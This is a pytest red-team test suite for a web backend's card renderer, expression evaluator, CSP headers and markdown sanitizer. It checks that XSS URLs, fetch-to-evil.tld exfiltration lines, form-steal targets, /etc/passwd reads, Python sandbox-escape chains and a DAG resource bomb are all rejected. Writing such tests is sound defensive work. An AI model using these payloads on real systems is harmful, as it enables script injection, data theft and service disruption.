"""Phase 0 + Phase 1 Automated Daybreak-Inspired CI Red-Team Security Test Suite (Backend).

Covers:
1. Exfiltration & URL smuggling (cards, to_markdown, desktop/web CSP, image allowlist, Tauri lib.rs)
2. Prototype pollution & attribute escape (state, derived, expr.py, local ops, card state API)
3. Markdown artifact sanitization in frame.py (static + live Node.js execution)
4. Resource exhaustion / DoS (expr.py bounds <50ms, oversized state, deeply nested partial JSON)
5. Cross-session authorization (PATCH/GET card state isolation & JWT-only enforcement)
"""
from __future__ import annotations

import json
import os
import re
import shutil
import subprocess
import time
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import httpx
import pytest
from fastapi import FastAPI, HTTPException
from fastapi.testclient import TestClient

from cognitrix.artifact_pages import frame
from cognitrix.cards import spec as card_spec
from cognitrix.cards.expr import (
    BLOCKED_KEYS,
    MAX_AST_DEPTH,
    MAX_AST_NODES,
    MAX_EVAL_STEPS,
    MAX_EXPR_LENGTH,
    MAX_OUTPUT_CHARS,
    ExprError,
    evaluate_derived,
    evaluate_expr,
    parse_expr,
    validate_expr,
)
from cognitrix.cards.spec import (
    MAX_BUTTON_STATE_JSON,
    MAX_STATE_BYTES,
    MAX_STATE_DEPTH,
    MAX_STATE_KEYS,
    CardError,
    button_message,
    normalize,
    to_markdown,
)
from cognitrix.cards.stream import (
    MAX_PARTIAL_JSON_BYTES,
    MAX_PARTIAL_JSON_DEPTH,
    CardDeltaStream,
    close_partial_json,
)

REPO_ROOT = Path(__file__).resolve().parent.parent
CANARY = 'CANARY_SECRET_9942'


def _parse_csp(policy: str) -> dict[str, str]:
    directives: dict[str, str] = {}
    for part in policy.split(';'):
        part = part.strip()
        if not part:
            continue
        name, _, value = part.partition(' ')
        directives[name] = value.strip()
    return directives


# ---------------------------------------------------------------------------
# 1. Exfiltration & URL Smuggling
# ---------------------------------------------------------------------------

UNSAFE_LINK_URLS = [
    '//evil.tld',
    '//evil.tld/phish?k=' + CANARY,
    '///evil.tld/x',
    '/\\evil.tld',
    'javascript:alert(1)',
    'JAVASCRIPT:alert(1)',
    'JavaScript:fetch("https://evil.tld")',
    'vbscript:msgbox(1)',
    'VBSCRIPT:msgbox(1)',
    'data:text/html,<script>alert(1)</script>',
    'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    'data:image/svg+xml,<svg onload=alert(1)>',
    'data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+',
    'file:///etc/passwd',
    'https://evil.tld/x\r\nInjected: 1',
    'https://evil.tld/with space',
    'https://evil.tld\\@good.tld/x',
    'http://good.tld/path\\escape',
]

UNSAFE_IMAGE_URLS = [
    '//evil.tld/pixel.png?k=' + CANARY,
    '///evil.tld/pixel.png',
    '/\\evil.tld/pixel.png',
    'http://evil.tld/pixel.png?k=' + CANARY,
    'https://evil.tld\\@good.tld/pixel.png',
    'https://good.tld/a\\b.png',
    'javascript:alert(1)',
    'vbscript:msgbox(1)',
    'data:text/html,<script>alert(1)</script>',
    'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    'data:image/svg+xml,<svg onload=alert(1)>',
    'data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+',
    '/api/v1/../secret.png',
    '/api/v1/%2e%2e/secret.png',
    '/api/v1/%252e%252e/secret.png',
    '/api/v1/%25252e%25252e/secret.png',
    '/api/v1/%5csecret.png',
    '/api/v1/%255csecret.png',
    '/api/v1/%2f/evil.png',
    '/api/v1/a%2f%2fb.png',
    '/api/v1/a%00b.png',
    '/api/v1/a%0d%0ab.png',
    '/api/v1/a%7fb.png',
    '/static/arbitrary.png',
    'file:///etc/passwd',
]


class TestExfiltrationAndUrlSmuggling:
    @pytest.mark.parametrize('bad_url', UNSAFE_LINK_URLS)
    def test_card_link_buttons_reject_smuggled_and_unsafe_urls(self, bad_url: str):
        raw = {
            'title': 'Link Fuzz',
            'children': [
                {'type': 'Actions', 'children': [{'type': 'LinkButton', 'label': 'Click', 'url': bad_url}]},
            ],
        }
        with pytest.raises(CardError):
            normalize(raw, strict=True)

        # Streaming lenient mode must also drop the unsafe button rather than letting it through.
        lenient = normalize(raw, strict=False)
        for block in lenient['blocks']:
            if block.get('type') == 'actions':
                for btn in block.get('buttons') or []:
                    assert btn.get('url') != bad_url

    @pytest.mark.parametrize('bad_url', UNSAFE_LINK_URLS)
    def test_card_explicit_v2_link_kind_rejects_unsafe_urls(self, bad_url: str):
        raw = {
            'version': 2,
            'title': 'V2 Link Fuzz',
            'children': [
                {'type': 'Actions', 'children': [{'type': 'Button', 'kind': 'link', 'label': 'Go', 'url': bad_url}]},
            ],
        }
        with pytest.raises(CardError):
            normalize(raw, strict=True)

    @pytest.mark.parametrize('bad_url', UNSAFE_IMAGE_URLS)
    def test_card_images_reject_unsafe_schemes_and_traversal(self, bad_url: str):
        raw = {
            'title': 'Image Fuzz',
            'children': [{'type': 'Image', 'url': bad_url, 'alt': 'Canary'}],
        }
        with pytest.raises(CardError):
            normalize(raw, strict=True)

        lenient = normalize(raw, strict=False)
        assert not [b for b in lenient['blocks'] if b.get('type') == 'image']

    def test_card_image_oversized_data_uri_rejected_and_external_https_flagged(self):
        huge_png = 'data:image/png;base64,' + ('A' * (card_spec.MAX_IMAGE_DATA + 16))
        with pytest.raises(CardError):
            normalize({'title': 'Huge', 'children': [{'type': 'Image', 'url': huge_png, 'alt': 'Huge'}]})

        ext_card = normalize({
            'title': 'External Canary',
            'children': [{'type': 'Image', 'url': f'https://evil.tld/p.png?k={CANARY}', 'alt': 'Remote'}],
        })
        assert ext_card['blocks'][0]['external'] is True

        tiny_png = 'data:image/png;base64,iVBORw0KGgo='
        safe_card = normalize({
            'title': 'Safe Inline',
            'children': [
                {'type': 'Image', 'url': tiny_png, 'alt': 'PNG'},
                {'type': 'Image', 'url': '/api/v1/artifacts/a1/raw', 'alt': 'API'},
            ],
        })
        assert safe_card['blocks'][0]['external'] is False
        assert safe_card['blocks'][1]['external'] is False

    @pytest.mark.parametrize('meta_html', [
        '<meta http-equiv="refresh" content="0;url=https://evil.tld">',
        "<META HTTP-EQUIV='ReFrEsH' CONTENT='0;url=https://evil.tld'>",
        '<meta http-equiv=refresh content=0;url=https://evil.tld>',
        '<meta charset="utf-8" http-equiv = " refresh " content="0;url=https://evil.tld">',
        '<meta/http-equiv=refresh content="0;url=https://evil.tld">',
        '<meta http-equiv="&#114;efresh" content="0;url=https://evil.tld">',
        '<meta name="a>b" http-equiv="refresh" content="0;url=https://evil.tld">',
    ])
    def test_embed_rejects_meta_http_equiv_refresh(self, meta_html: str):
        raw = {
            'version': 2,
            'title': 'Redirect Embed',
            'children': [
                {
                    'type': 'Embed',
                    'title': 'Widget',
                    'html': f'<div>hi</div>{meta_html}',
                    'fallback': 'Safe fallback.',
                },
            ],
        }
        with pytest.raises(CardError) as err:
            normalize(raw, strict=True)
        assert any('refresh' in i.lower() for i in err.value.issues)

        lenient = normalize(raw, strict=False)
        assert not [b for b in lenient['blocks'] if b.get('type') == 'embed']

    def test_embed_raw_html_never_leaks_in_to_markdown(self):
        raw_html = (
            f'<script>fetch("https://evil.tld/?k={CANARY}")</script>'
            f'<img src="https://evil.tld/leak.png?k={CANARY}" onerror="alert(1)">'
            '<iframe src="https://evil.tld/frame"></iframe>'
            '<div onclick="steal()">PAYLOAD_HTML_MARKER</div>'
        )
        card = normalize({
            'version': 2,
            'title': 'Interactive Widget',
            'children': [
                {
                    'type': 'Embed',
                    'title': 'Widget',
                    'html': raw_html,
                    'fallback': 'Safe plain-text summary of widget.',
                },
            ],
        })
        md = to_markdown(card)
        assert 'Safe plain-text summary of widget.' in md
        for forbidden in (
            '<script',
            '<img',
            '<iframe',
            'onerror',
            'onclick',
            'evil.tld',
            CANARY,
            'PAYLOAD_HTML_MARKER',
        ):
            assert forbidden not in md

    def test_desktop_and_web_csp_enforce_strict_directives(self, monkeypatch, tmp_path):
        from cognitrix.api import main

        monkeypatch.delenv('COGNITRIX_CSP', raising=False)
        monkeypatch.delenv('COGNITRIX_IMAGE_ALLOWLIST', raising=False)

        # Web _DEFAULT_CSP
        monkeypatch.delenv('COGNITRIX_DESKTOP', raising=False)
        web_policy = main._content_security_policy()
        assert web_policy == main._DEFAULT_CSP
        web_d = _parse_csp(web_policy)
        assert web_d['script-src'] == "'self' 'wasm-unsafe-eval'"
        assert web_d['object-src'] == "'none'"
        assert web_d['frame-ancestors'] == "'none'"
        assert web_d['img-src'] == "'self' data: blob:"
        assert 'https:' not in web_d['img-src']
        assert 'http:' not in web_d['img-src']
        assert "'unsafe-inline'" not in web_d['script-src']
        assert "'unsafe-eval'" not in web_d['script-src']

        # Desktop _DESKTOP_CSP
        monkeypatch.setenv('COGNITRIX_DESKTOP', '1')
        desk_policy = main._content_security_policy()
        assert desk_policy == main._DESKTOP_CSP
        desk_d = _parse_csp(desk_policy)
        assert desk_d['script-src'] == "'self' 'wasm-unsafe-eval'"
        assert desk_d['object-src'] == "'none'"
        assert desk_d['frame-ancestors'] == "'none'"
        assert desk_d['img-src'] == "'self' data: blob:"
        assert 'https:' not in desk_d['img-src']
        assert "'unsafe-inline'" not in desk_d['script-src']
        assert "'unsafe-eval'" not in desk_d['script-src']

        # Verify HTTP middleware delivers _DESKTOP_CSP on HTML responses
        build = tmp_path / 'dist'
        build.mkdir()
        (build / 'index.html').write_text('<!doctype html><title>App</title>', encoding='utf-8')
        monkeypatch.setattr(main, 'FRONTEND_BUILD_DIR', build)
        client = TestClient(main.app)
        resp = client.get('/home')
        assert resp.status_code == 200
        assert resp.headers.get('content-security-policy') == main._DESKTOP_CSP

    @pytest.mark.parametrize('payload', [
        "https://cdn.example.com; script-src 'unsafe-inline'",
        "https://cdn.example.com; object-src *",
        "https://cdn.example.com\r\nX-Evil: 1",
        "https://cdn.example.com\nscript-src 'unsafe-eval'",
        'https://cdn.example.com https://evil.tld',
        'https://*.evil.tld',
        '*',
        'http://evil.tld',
        'javascript:alert(1)',
        'data:text/html,<script>alert(1)</script>',
        'https://cdn.example.com/path?k=' + CANARY,
        'https://user:pass@cdn.example.com',
        "https://cdn.example.com'unsafe-inline'",
        'https://cdn.example.com\\evil',
    ])
    def test_image_allowlist_rejects_csp_header_injection(self, monkeypatch, payload: str):
        from cognitrix.api import main

        monkeypatch.delenv('COGNITRIX_CSP', raising=False)
        monkeypatch.delenv('COGNITRIX_DESKTOP', raising=False)
        assert main._parse_image_allowlist(payload) == []

        monkeypatch.setenv('COGNITRIX_IMAGE_ALLOWLIST', f'https://trusted.example.com, {payload}')
        policy = main._content_security_policy()
        directives = _parse_csp(policy)
        assert directives['img-src'] == "'self' data: blob: https://trusted.example.com"
        assert directives['script-src'] == "'self' 'wasm-unsafe-eval'"
        assert "'unsafe-inline'" not in directives['script-src']
        assert "'unsafe-eval'" not in directives['script-src']
        assert directives['object-src'] == "'none'"
        assert '\r' not in policy and '\n' not in policy
        assert len(directives) == len(_parse_csp(main._DEFAULT_CSP))

    def test_tauri_desktop_lib_rs_blocks_data_scheme(self):
        lib_rs = (REPO_ROOT / 'desktop' / 'src-tauri' / 'src' / 'lib.rs').read_text(encoding='utf-8')
        nav_match = re.search(
            r'pub\(crate\)\s+fn\s+allow_navigation\s*\([^)]*\)\s*->\s*bool\s*\{(?P<body>.*?)\n\}',
            lib_rs,
            re.DOTALL,
        )
        assert nav_match is not None
        nav_body = nav_match.group('body')
        assert '"data"' not in nav_body
        assert 'url.scheme() == "data"' not in nav_body

        browser_match = re.search(
            r'fn\s+is_browser_link\s*\([^)]*\)\s*->\s*bool\s*\{(?P<body>.*?)\n\}',
            lib_rs,
            re.DOTALL,
        )
        assert browser_match is not None
        assert '"data"' not in browser_match.group('body')
        assert 'matches!(url.scheme(), "http" | "https" | "mailto")' in browser_match.group('body')


# ---------------------------------------------------------------------------
# 2. Prototype Pollution & Attribute Escape
# ---------------------------------------------------------------------------

DANGEROUS_KEYS = [
    '__proto__',
    'constructor',
    'prototype',
    '__class__',
    '__globals__',
    '__subclasses__',
    '__builtins__',
    '__import__',
    '__mro__',
    '__bases__',
    '__code__',
    '__dict__',
    '__custom_dunder__',
]


class TestPrototypePollutionAndAttributeEscape:
    @pytest.mark.parametrize('key', DANGEROUS_KEYS)
    def test_blocked_keys_rejected_in_card_state_root_and_nested(self, key: str):
        with pytest.raises(CardError):
            normalize({
                'version': 2,
                'title': 'State Poison',
                'state': {key: {'isAdmin': True}},
                'children': [{'type': 'Text', 'text': 'hi'}],
            })

        with pytest.raises(CardError):
            normalize({
                'version': 2,
                'title': 'Nested State Poison',
                'state': {'safe': {key: 'evil'}},
                'children': [{'type': 'Text', 'text': 'hi'}],
            })

        # Lenient mode strips blocked keys rather than keeping them
        lenient = normalize(
            {
                'version': 2,
                'title': 'Lenient Poison',
                'state': {'ok': 1, key: 'evil', 'nested': {'a': 1, key: 'evil'}},
                'children': [{'type': 'Text', 'text': 'hi'}],
            },
            strict=False,
        )
        assert key not in (lenient.get('state') or {})
        assert key not in (lenient.get('state', {}).get('nested') or {})

    @pytest.mark.parametrize('key', DANGEROUS_KEYS)
    def test_blocked_keys_rejected_in_card_derived(self, key: str):
        with pytest.raises(CardError):
            normalize({
                'version': 2,
                'title': 'Derived Key Poison',
                'state': {'x': 1},
                'derived': {key: 'state.x + 1'},
                'children': [{'type': 'Text', 'text': 'hi'}],
            })

        with pytest.raises(CardError):
            normalize({
                'version': 2,
                'title': 'Derived Expr Poison',
                'state': {'x': 1},
                'derived': {'out': f'state.{key}'},
                'children': [{'type': 'Text', 'text': 'hi'}],
            })

    @pytest.mark.parametrize('key', DANGEROUS_KEYS)
    def test_blocked_keys_rejected_in_expr_py(self, key: str):
        assert {'__proto__', 'constructor', 'prototype', '__class__', '__globals__', '__subclasses__'} <= BLOCKED_KEYS
        # 1. Direct dot access
        with pytest.raises(ExprError):
            parse_expr(f'state.{key}')
        with pytest.raises(ExprError):
            evaluate_expr(f'state.{key}', {'a': 1})

        # 2. Static bracket access
        with pytest.raises(ExprError):
            parse_expr(f'state["{key}"]')
        with pytest.raises(ExprError):
            evaluate_expr(f'state["{key}"]', {'a': 1})

        # 3. Bare identifier
        with pytest.raises(ExprError):
            parse_expr(key)

        # 4. Dynamic computed subscript escape attempt
        with pytest.raises(ExprError):
            evaluate_expr('state[k]', {'a': 1, 'k': key})

        # 5. Collection helpers (pluck, filter, sortBy)
        rows = [{'name': 'ok'}]
        with pytest.raises(ExprError):
            evaluate_expr(f'pluck(state.rows, "{key}")', {'rows': rows})
        with pytest.raises(ExprError):
            evaluate_expr(f'pluck(state.rows, "nested.{key}")', {'rows': rows})
        with pytest.raises(ExprError):
            evaluate_expr(f'filter(state.rows, "{key}", "==", "x")', {'rows': rows})
        with pytest.raises(ExprError):
            evaluate_expr(f'sortBy(state.rows, "{key}", "asc")', {'rows': rows})

        # 6. evaluate_derived rejects blocked derived key and ignores poisoned state key
        with pytest.raises(ExprError):
            evaluate_derived({'a': 1}, {key: 'state.a'})
        merged = evaluate_derived({key: 'poison', 'a': 2}, {'b': 'state.a * 2'})
        assert key not in merged
        assert merged == {'a': 2, 'b': 4}

    @pytest.mark.parametrize('payload', [
        'eval("1+1")',
        'exec("import os")',
        '__import__("os")',
        'getattr(state, "__class__")',
        'open("/etc/passwd")',
        'state.x()',
        '(state.fn)()',
        '"".__class__.__mro__[1].__subclasses__()',
        'state.a["__class__"]["__bases__"]',
    ])
    def test_expr_py_blocks_code_execution_and_python_gadget_chains(self, payload: str):
        with pytest.raises(ExprError):
            validate_expr(payload, known_state_keys={'a', 'x', 'fn'})
        with pytest.raises(ExprError):
            evaluate_expr(payload, {'a': {}, 'x': 1, 'fn': 'x'})

    @pytest.mark.parametrize('key', DANGEROUS_KEYS)
    def test_blocked_keys_rejected_in_local_ops_and_controls(self, key: str):
        # local set / toggle / inc / reset ops
        for op in (
            {'op': 'set', 'key': key, 'value': 1},
            {'op': 'set', 'key': 'safe', 'value': {key: 1}},
            {'op': 'toggle', 'key': key},
            {'op': 'inc', 'key': key, 'delta': 1},
            {'op': 'reset', 'keys': [key]},
        ):
            with pytest.raises(CardError):
                normalize({
                    'version': 2,
                    'title': 'Op Poison',
                    'state': {'safe': 0},
                    'children': [
                        {'type': 'Actions', 'children': [{'type': 'Button', 'kind': 'local', 'label': 'Run', 'ops': [op]}]},
                    ],
                })

        # Control bindings & includeState
        for block in (
            {'type': 'Slider', 'label': 'S', 'stateKey': key, 'min': 0, 'max': 10},
            {'type': 'Toggle', 'label': 'T', 'stateKey': key},
            {'type': 'Input', 'label': 'I', 'stateKey': key},
            {'type': 'Select', 'label': 'Sel', 'stateKey': key, 'options': ['a']},
            {'type': 'Actions', 'children': [{'type': 'Button', 'label': 'Send', 'action': 'go', 'includeState': [key]}]},
        ):
            with pytest.raises(CardError):
                normalize({'version': 2, 'title': 'Control Poison', 'children': [block]})

    @pytest.mark.asyncio
    async def test_patch_card_state_api_blocks_prototype_and_dunder_keys(self, tmp_path):
        from cognitrix.api.routes import sessions as routes
        from cognitrix.api.routes.sessions import CardStatePatch

        await _init_state_db(tmp_path)
        session = await _create_owned_session('alice')
        ctx = _auth_ctx('alice')
        sid = str(session.id)

        for key in DANGEROUS_KEYS:
            for bad_payload in (
                {key: True},
                {'nested': {key: 'polluted'}},
                {'arr': [{key: 1}]},
            ):
                with pytest.raises(HTTPException) as exc:
                    await routes.patch_card_state(sid, 'card_sec', CardStatePatch(state=bad_payload), ctx)
                assert exc.value.status_code == 422


# ---------------------------------------------------------------------------
# 3. Markdown Artifact Sanitization in frame.py
# ---------------------------------------------------------------------------


class TestFrameMarkdownSanitization:
    def test_frame_csp_and_sanitizer_contract(self):
        csp = frame.content_security_policy()
        assert "connect-src 'none'" in csp
        assert 'sandbox ' in csp
        assert 'allow-same-origin' not in csp

        doc = frame.render('# Title', 'markdown', 'Audit')
        assert 'document.createElement("template")' in doc
        assert 'sanitizeMarkdown(tpl.content)' in doc
        for tag in ('script', 'iframe', 'object', 'embed', 'style'):
            assert tag in doc

    def test_frame_sanitize_markdown_strips_xss_vectors_in_node(self):
        node = shutil.which('node')
        if not node:
            pytest.skip('node is not available')

        doc = frame.render('# Red Team', 'markdown', 'Red Team')
        scripts = re.findall(r'<script>(.*?)</script>', doc, re.DOTALL)
        assert len(scripts) >= 2
        md_script = scripts[-1]

        fn_match = re.search(r'(function sanitizeMarkdown\(root\)\{.*?\})if\(window\.marked\)', md_script)
        assert fn_match is not None
        sanitize_src = fn_match.group(1)

        harness = sanitize_src + r"""
function makeEl(tag, attrs) {
  return {
    tag: tag.toLowerCase(),
    removed: false,
    attributes: Object.entries(attrs || {}).map(([name, value]) => ({ name, value })),
    remove() { this.removed = true; },
    removeAttribute(name) { this.attributes = this.attributes.filter(a => a.name !== name); },
    removeAttributeNS(_ns, local) {
      this.attributes = this.attributes.filter(a => a.name !== 'xlink:' + local);
    },
  };
}

const nodes = [
  makeEl('script', {}),
  makeEl('iframe', { src: 'https://evil.tld', srcdoc: '<script>alert(1)</script>' }),
  makeEl('object', { data: 'https://evil.tld/x.swf' }),
  makeEl('embed', { src: 'https://evil.tld/x.swf' }),
  makeEl('style', {}),
  makeEl('form', { action: 'https://evil.tld/steal' }),
  makeEl('base', { href: 'https://evil.tld/' }),
  makeEl('meta', { 'http-equiv': 'refresh', content: '0;url=https://evil.tld' }),
  makeEl('link', { rel: 'stylesheet', href: 'https://evil.tld/exfil.css' }),
  makeEl('template', {}),
  makeEl('div', { onclick: 'alert(1)', ONMOUSEOVER: 'alert(2)', onfocus: 'alert(3)', 'data-ok': '1' }),
  makeEl('a', { href: 'javascript:alert(1)' }),
  makeEl('a', { href: '  \u0001JaVa\tScRiPt:alert(1)' }),
  makeEl('a', { href: 'vbscript:msgbox(1)' }),
  makeEl('a', { href: 'data:text/html,<script>alert(1)</script>' }),
  makeEl('a', { href: '//evil.tld/phish' }),
  makeEl('a', { href: 'https://safe.example.com/page' }),
  makeEl('img', { src: 'javascript:alert(1)', onerror: 'alert(2)' }),
  makeEl('img', { src: 'data:text/html;base64,PHNjcmlwdD4=', onload: 'alert(1)' }),
  makeEl('img', { src: 'data:image/png;base64,iVBORw0KGgo=', onerror: 'alert(1)' }),
  makeEl('button', { formaction: 'javascript:alert(1)', srcdoc: '<script>1</script>' }),
  makeEl('use', { 'xlink:href': 'javascript:alert(1)' }),
];

const root = {
  querySelectorAll(sel) {
    if (sel === '*') return nodes.filter(n => !n.removed);
    const wanted = new Set(sel.split(',').map(s => s.trim().toLowerCase()));
    return nodes.filter(n => !n.removed && wanted.has(n.tag));
  },
};

sanitizeMarkdown(root);
console.log(JSON.stringify(nodes.map(n => ({
  tag: n.tag,
  removed: n.removed,
  attrs: Object.fromEntries(n.attributes.map(a => [a.name, a.value])),
}))));
"""
        node_env = {k: v for k, v in os.environ.items() if k not in ('LD_LIBRARY_PATH', 'LD_PRELOAD')}
        proc = subprocess.run([node, '-e', harness], text=True, capture_output=True, timeout=15, env=node_env)
        assert proc.returncode == 0, proc.stderr
        out = json.loads(proc.stdout)

        # First 10 elements are dangerous tags -> all removed
        for item in out[:10]:
            assert item['removed'] is True, f'Dangerous tag <{item["tag"]}> was not stripped'

        rest = out[10:]
        assert rest[0]['attrs'] == {'data-ok': '1'}  # all on* stripped
        assert rest[1]['attrs'] == {}  # javascript:
        assert rest[2]['attrs'] == {}  # obfuscated javascript:
        assert rest[3]['attrs'] == {}  # vbscript:
        assert rest[4]['attrs'] == {}  # data:text/html
        assert rest[5]['attrs'] == {}  # //evil.tld
        assert rest[6]['attrs'] == {'href': 'https://safe.example.com/page'}
        assert rest[7]['attrs'] == {}  # img javascript: + onerror
        assert rest[8]['attrs'] == {}  # img data:text/html + onload
        assert rest[9]['attrs'] == {'src': 'data:image/png;base64,iVBORw0KGgo='}
        assert rest[10]['attrs'] == {}  # formaction + srcdoc
        assert rest[11]['attrs'] == {}  # xlink:href


# ---------------------------------------------------------------------------
# 4. Resource Exhaustion / DoS
# ---------------------------------------------------------------------------


class TestResourceExhaustionDoS:
    def test_expr_length_over_512_fails_fast(self):
        long_expr = '1+' * 300 + '1'
        assert len(long_expr) > MAX_EXPR_LENGTH
        t0 = time.perf_counter()
        with pytest.raises(ExprError):
            parse_expr(long_expr)
        elapsed_ms = (time.perf_counter() - t0) * 1000
        assert elapsed_ms < 50.0, f'Length check took {elapsed_ms:.1f}ms'

    def test_expr_depth_over_16_fails_fast(self):
        deep_exprs = [
            '(' * (MAX_AST_DEPTH + 4) + '1' + ')' * (MAX_AST_DEPTH + 4),
            '!' * (MAX_AST_DEPTH + 4) + 'true',
            '1+' * (MAX_AST_DEPTH + 4) + '1',
            'a?' * (MAX_AST_DEPTH + 4) + '1' + ':2' * (MAX_AST_DEPTH + 4),
        ]
        for expr_src in deep_exprs:
            assert len(expr_src) <= MAX_EXPR_LENGTH
            t0 = time.perf_counter()
            with pytest.raises(ExprError):
                parse_expr(expr_src)
            elapsed_ms = (time.perf_counter() - t0) * 1000
            assert elapsed_ms < 50.0, f'Depth check took {elapsed_ms:.1f}ms for {expr_src[:32]}'

    def test_expr_ast_nodes_over_128_fails_fast(self):
        # Flat array of 130 literals: depth=2, length=261 <= 512, nodes=131 > 128
        many_nodes = '[' + ','.join(['1'] * (MAX_AST_NODES + 2)) + ']'
        assert len(many_nodes) <= MAX_EXPR_LENGTH
        t0 = time.perf_counter()
        with pytest.raises(ExprError):
            parse_expr(many_nodes)
        elapsed_ms = (time.perf_counter() - t0) * 1000
        assert elapsed_ms < 50.0, f'AST node limit check took {elapsed_ms:.1f}ms'

    def test_expr_eval_steps_over_2000_fails_fast(self):
        big_arr = list(range(MAX_EVAL_STEPS + 500))
        for expr_src in ('sum(state.arr)', 'filter(state.arr, null, "==", 999999)'):
            t0 = time.perf_counter()
            with pytest.raises(ExprError):
                evaluate_expr(expr_src, {'arr': big_arr})
            elapsed_ms = (time.perf_counter() - t0) * 1000
            assert elapsed_ms < 50.0, f'Step limit check took {elapsed_ms:.1f}ms for {expr_src}'

    def test_expr_output_over_4000_chars_fails_fast(self):
        chunk = 'A' * 1500
        assert len(chunk) * 3 > MAX_OUTPUT_CHARS
        for expr_src in ('concat(state.s, state.s, state.s)', 'state.s + state.s + state.s'):
            t0 = time.perf_counter()
            with pytest.raises(ExprError):
                evaluate_expr(expr_src, {'s': chunk})
            elapsed_ms = (time.perf_counter() - t0) * 1000
            assert elapsed_ms < 50.0, f'Output limit check took {elapsed_ms:.1f}ms for {expr_src}'

    def test_card_spec_rejects_oversized_state(self):
        # >64 keys
        too_many_keys = {f'k{i}': i for i in range(MAX_STATE_KEYS + 1)}
        with pytest.raises(CardError):
            normalize({'version': 2, 'title': 'Keys', 'state': too_many_keys, 'children': [{'type': 'Text', 'text': 'x'}]})

        # Depth >3 (nested dict and nested list)
        deep_dict = {'a': {'b': {'c': {'d': 1}}}}
        deep_list = {'a': [[[[1]]]]}
        assert MAX_STATE_DEPTH == 3
        for deep in (deep_dict, deep_list):
            with pytest.raises(CardError):
                normalize({'version': 2, 'title': 'Depth', 'state': deep, 'children': [{'type': 'Text', 'text': 'x'}]})

        # >32KB serialized state on card
        oversized_card_state = {'blob': 'x' * (MAX_STATE_BYTES + 100)}
        with pytest.raises(CardError):
            normalize({'version': 2, 'title': 'Bytes', 'state': oversized_card_state, 'children': [{'type': 'Text', 'text': 'x'}]})

    @pytest.mark.asyncio
    async def test_api_card_state_rejects_oversized_payloads(self, tmp_path):
        from cognitrix.api.routes import sessions as routes
        from cognitrix.api.routes.sessions import CardStatePatch

        await _init_state_db(tmp_path)
        session = await _create_owned_session('alice')
        ctx = _auth_ctx('alice')
        sid = str(session.id)

        # >64 keys
        with pytest.raises(HTTPException) as exc_keys:
            await routes.patch_card_state(sid, 'card_k', CardStatePatch(state={f'k{i}': i for i in range(65)}), ctx)
        assert exc_keys.value.status_code == 422

        # Depth >3
        with pytest.raises(HTTPException) as exc_depth:
            await routes.patch_card_state(sid, 'card_d', CardStatePatch(state={'a': {'b': {'c': {'d': 1}}}}), ctx)
        assert exc_depth.value.status_code == 422

        # >32KB API cap (also exceeds legacy 16KB cap)
        with pytest.raises(HTTPException) as exc_bytes:
            await routes.patch_card_state(sid, 'card_b', CardStatePatch(state={'blob': 'x' * (MAX_STATE_BYTES + 100)}), ctx)
        assert exc_bytes.value.status_code == 422

    def test_sec2_derived_10_layer_dag_bomb_fails_fast_without_oom(self):
        # <1 KB 10-layer 10-wide derived DAG bomb (10^10 logical leaf elements)
        derived = {'d0': '[1,2,3,4,5,6,7,8,9,10]'}
        for layer in range(1, 10):
            prev = f'd{layer - 1}'
            derived[f'd{layer}'] = '[' + ','.join([prev] * 10) + ']'
        payload = json.dumps(derived)
        assert len(payload) < 1024

        t0 = time.perf_counter()
        with pytest.raises(ExprError):
            evaluate_derived({}, derived)
        elapsed_ms = (time.perf_counter() - t0) * 1000
        assert elapsed_ms < 50.0, f'DAG bomb evaluation took {elapsed_ms:.1f}ms'

        # Even if a pre-built Python aliased DAG reaches _resolve_str / to_markdown,
        # the incremental bounded serializer truncates immediately without OOM.
        node: Any = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]
        for _ in range(10):
            node = [node] * 10
        t1 = time.perf_counter()
        resolved = card_spec._resolve_str(node, {})
        elapsed_ser_ms = (time.perf_counter() - t1) * 1000
        assert len(resolved) <= MAX_OUTPUT_CHARS
        assert elapsed_ser_ms < 50.0, f'Bounded _resolve_str took {elapsed_ser_ms:.1f}ms'

    def test_sec2_overflow_error_guarded_in_literals_state_and_arithmetic(self):
        # Overflowing integer literal (10**400) rejected cleanly with ExprError
        with pytest.raises(ExprError):
            parse_expr('1' + '0' * 400)

        # State containing 10**400 never raises uncaught OverflowError
        huge_int = 10 ** 400
        assert evaluate_expr('a', {'a': huge_int}) is None
        assert evaluate_expr('a + 1', {'a': huge_int}) is None
        assert evaluate_expr('a - 1', {'a': huge_int}) is None
        assert evaluate_expr('a * 2', {'a': huge_int}) is None
        assert evaluate_expr('a / 2', {'a': huge_int}) is None
        assert evaluate_expr('a % 2', {'a': huge_int}) is None
        assert evaluate_expr('!a', {'a': huge_int}) is True
        assert evaluate_expr('fmtNumber(a)', {'a': huge_int}) == ''

        # Arithmetic overflowing IEEE-754 float range returns None (matching JS Number.isFinite)
        assert evaluate_expr('a * b', {'a': 10 ** 200, 'b': 10 ** 200}) is None
        assert evaluate_expr('a + b', {'a': 10 ** 308, 'b': 10 ** 308}) is None
        assert evaluate_expr('a / b', {'a': 10 ** 308, 'b': 1e-10}) is None
        assert evaluate_expr('sum([a, b])', {'a': 10 ** 308, 'b': 10 ** 308}) is None

        # Manually constructed '**' BinaryNode also guards OverflowError
        from cognitrix.cards.expr import BinaryNode, LiteralNode, _EvalContext, _eval_node

        ctx = _EvalContext({}, None, None)
        assert _eval_node(BinaryNode('**', LiteralNode(10), LiteralNode(400)), ctx) is None

    def test_close_partial_json_handles_deep_nesting_and_oversized_input_safely(self):
        # Deeply nested objects & arrays well beyond MAX_PARTIAL_JSON_DEPTH
        deep_obj = '{"a":' * (MAX_PARTIAL_JSON_DEPTH + 100) + '1'
        deep_arr = '{"a":' + ('[' * (MAX_PARTIAL_JSON_DEPTH + 100)) + '1'
        deep_mixed = ('{"a":[' * 100) + '"unterminated'
        oversized = '{"title":"' + ('a' * (MAX_PARTIAL_JSON_BYTES + 500)) + '"}'

        for payload in (deep_obj, deep_arr, deep_mixed, oversized):
            t0 = time.perf_counter()
            result = close_partial_json(payload)
            elapsed_ms = (time.perf_counter() - t0) * 1000
            assert result is None
